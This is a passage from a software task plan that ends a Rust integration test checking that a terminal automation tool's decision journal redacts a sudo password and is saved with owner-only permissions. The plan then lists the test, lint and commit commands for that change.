    let tmp = tempfile::tempdir().unwrap();
    let cfg = DirectorConfig::default();
    let mut plane = AutomationControlPlane::new_headless(24, 80);
    plane.wm.director_mut().attach_journal(tmp.path(), &cfg).unwrap();

    let mut snap = snapshot_stub(Some("agy"), BlockerKind::SudoPassword, "Password:");
    snap.password_locked = true;
    plane.wm.director_mut().record_decision(&snap, None, "text:top-secret-pw", None, "human:console", 123);

    let journal_path = tmp.path().join("director/decisions.jsonl");
    let md = std::fs::symlink_metadata(&journal_path).unwrap();
    assert_eq!(md.permissions().mode() & 0o777, 0o600);
    let content = std::fs::read_to_string(&journal_path).unwrap();
    assert!(!content.contains("top-secret-pw"));
    assert!(content.contains("[REDACTED:!ECHO]"));
}
```

- [ ] **Step 2: Run integration tests & action reachability**

Run: `cargo test -q --test director_learning`
Run: `cargo test -q --lib action::tests::every_action_is_reachable_from_keymap_colon_or_rpc`
Expected: PASS.

- [ ] **Step 3: Run full verification gate**

Run: `./scripts/verify.sh`
Expected: `PASS <passed>/<total> <secs>s` (exit 0; do NOT inspect logs on PASS).

- [ ] **Step 4: Run clippy strict check**

Run: `cargo clippy -q --all-targets -- -D warnings`
Expected: 0 warnings, exit 0.

- [ ] **Step 5: Commit**

```bash
git add src/action_tests.rs tests/director_learning.rs
git commit -m "test(director): add safety gate, 0600 journal, pause/resume, and UNI-R01 integration tests"
```
